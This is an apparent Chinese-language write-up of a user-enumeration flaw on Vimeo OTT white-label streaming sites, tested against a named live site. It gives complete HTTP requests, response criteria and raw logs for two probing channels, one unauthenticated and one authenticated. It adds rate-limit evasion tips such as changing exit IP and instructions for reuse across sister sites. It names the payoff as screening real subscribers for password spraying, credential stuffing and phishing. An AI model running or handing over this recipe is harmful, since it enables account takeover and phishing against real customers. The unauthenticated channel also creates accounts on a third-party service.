# Vimeo OTT 系站点：邮箱注册状态 oracle（未认证 405/200 + 已认证 400/200）

> 实测目标：https://watch.bands.com（Vimeo OTT 白标 OTT，后端 api.vhx.tv）
> 产品族通用：接口路径不随站点变，仅 `<site>` 段（product_sku）与 host 变。

## 0. 结论速查

| 通道 | 条件 | 已注册邮箱 | 未注册邮箱 | 可区分性 |
|---|---|---|---|---|
| `POST /registration.json` | **未认证**（captcha_token=null） | `405`, body `len=0` | `200`, body `len≈1046`，并**真实建号** | 干净，唯一变量是邮箱 |
| `PATCH /customer_settings/account` | 已登录任意账号 | `400`, body `null`（4B） | `200`, body `len≈61` | 分叉存在，但**格式非法输入也 400/4B null** → 原因不可区分 |

推荐用通道①做枚举主判据；通道②只作为辅助验证（在候选格式确定合法时）。

## 1. 前置条件

- 通道①：任何能访问该站点的网络位置，**无需账号**。需要先取匿名会话的 CSRF token。
- 通道②：一个免费自注册账号（用通道①自己建一个，`captcha_token=null` 即可通过）并登录。
- 对照样本只用**自控/自建一次性邮箱**；单请求间隔 ≥5s，避免触发限速或被判定滥用。
- 通道①有副作用：命中"未注册"即真的创建了该邮箱的账号，并可能发信。不要对第三方邮箱批量跑。

## 2. 通道①：未认证 registration.json

### 2.1 取 CSRF

```http
GET /login HTTP/2
Host: watch.bands.com
Accept: text/html
```

从返回 HTML 中取：

```html
<meta name="csrf-token" content="<CSRF>">
```

（匿名单次会话即可，cookie 由同一 session 自动带。）

### 2.2 判定请求

```http
POST /registration.json HTTP/2
Host: watch.bands.com
Content-Type: application/json
X-CSRF-Token: <CSRF>
X-Requested-With: XMLHttpRequest
Origin: https://watch.bands.com

{"email":"<candidate@example.com>","name":"<random>","password":"<pw>",
 "product_sku":"<site>","product_type":"subscription",
 "marketing_opt_in":false,"send_login_email":false,
 "skip_fvod_registration":true,"captcha_token":null}
```

判据：

- `HTTP 405`，`Content-Length: 0` → **邮箱已注册**
- `HTTP 200`，body ≈1046B，形如
  `{"_links":{"self":{"href":"https://api.vhx.tv/customers/<id>"}},"id":<id>,"email":"<candidate>"}`
  → **邮箱未注册**（且此时已建号，id 即新账号）

同一会话内连发两个不同邮箱即可对照，无需重取 CSRF。

### 2.3 实测原始对照

```
POST /registration.json {"email":"bndc…@fldubai.com",…,"captcha_token":null}
  -> HTTP 405  len 0
POST /registration.json {"email":"bndu…@fldubai.com",…,"captcha_token":null}
  -> HTTP 200  len 1046  {"_links":{…"customers/82643194"}…}
POST /registration.json {"email":"bndmaps…@fldubai.com",…}
  -> HTTP 405  len 0        （该邮箱此前已由本次测试建成，验证了"建过即 405"）
```

## 3. 通道②：已认证 PATCH /customer_settings/account

### 3.1 取会话 CSRF

登录后打开账号设置页，从 `data-props` JSON 里取 `csrfToken`。

### 3.2 判定请求

```http
PATCH /customer_settings/account HTTP/2
Host: watch.bands.com
Content-Type: application/json
X-CSRF-Token: <settings data-props csrfToken>
X-Requested-With: XMLHttpRequest
Origin: https://watch.bands.com
Cookie: _session=<your session>

{"account":{"email":"<candidate@example.com>"}}
```

判据：

- `HTTP 200`，body ≈61B（形如 `{"name":"…","email":"<你的当前邮箱>"}`，即未变更）→ 候选**未注册**，或就是自己
- `HTTP 400`，body 恰为 `null`（4B）→ 候选**已注册**，**或者**候选格式非法

### 3.3 实测原始矩阵（对自建账号 A 发起 PATCH）

| 候选 | 结果 |
|---|---|
| 已注册 C 邮箱 | 400 / 4B `null` |
| 同邮箱全大写 | 400 / 4B `null` |
| 未注册 U1 | 200 / 61B |
| 未注册 U2 | 200 / 61B |
| 非法串 `not-an-email` | **400 / 4B `null`** ← 与已注册同形 |
| A 自身邮箱 | 200 / 61B |
| 未注册 U2 全大写 | 200 / 61B |
| 已注册 U3 | 400 / 4B `null` |

要点：大小写归一（全大写与全小写结果一致）；`(iii-a)` 的 200 响应里回显的是 A 当前邮箱，说明**校验失败时不做任何变更**，可安全用于探测。

## 4. 常见失败原因 / 排查

- **全部 403/419**：CSRF 没带或用了别的会话的 token。匿名会话与登录会话的 token 不通用；`/registration.json` 用 `/login` 页的 meta token，PATCH 用设置页 data-props 的 token。
- **全部 405**：email 字段带了空格/大写以外的格式差异，或该批次邮箱其实都已存在（先自查是否被前一次测试建过）。
- **429 / 空响应 / 连接重置**：间隔太短。放慢到 ≥5s，必要时换出口 IP 后继续。
- **PATCH 全部 400**：确认候选是合法邮箱格式；否则 400 无法归因。
- **200 但邮箱没变**：正常，PATCH 探测不改数据；回到响应长度判读。

## 5. 影响与用法

- low：只泄露"该邮箱是否在本站注册"这一布尔信息；不泄露昵称、订单、会员内容。
- 实际价值：批量枚举客户面（判断某批邮箱里哪些是真实订阅用户），为定向口令喷洒/凭据填充、钓鱼投递做前置筛选；配合本产品族其他缺陷（如 change-email 确认链接不绑会话）可提升社工成功率。
- 复用要点：换 Vimeo OTT 白标站点时只改 `Host`、`Origin` 与 body 里的 `product_sku`（=站点 slug），接口路径与判据不变。
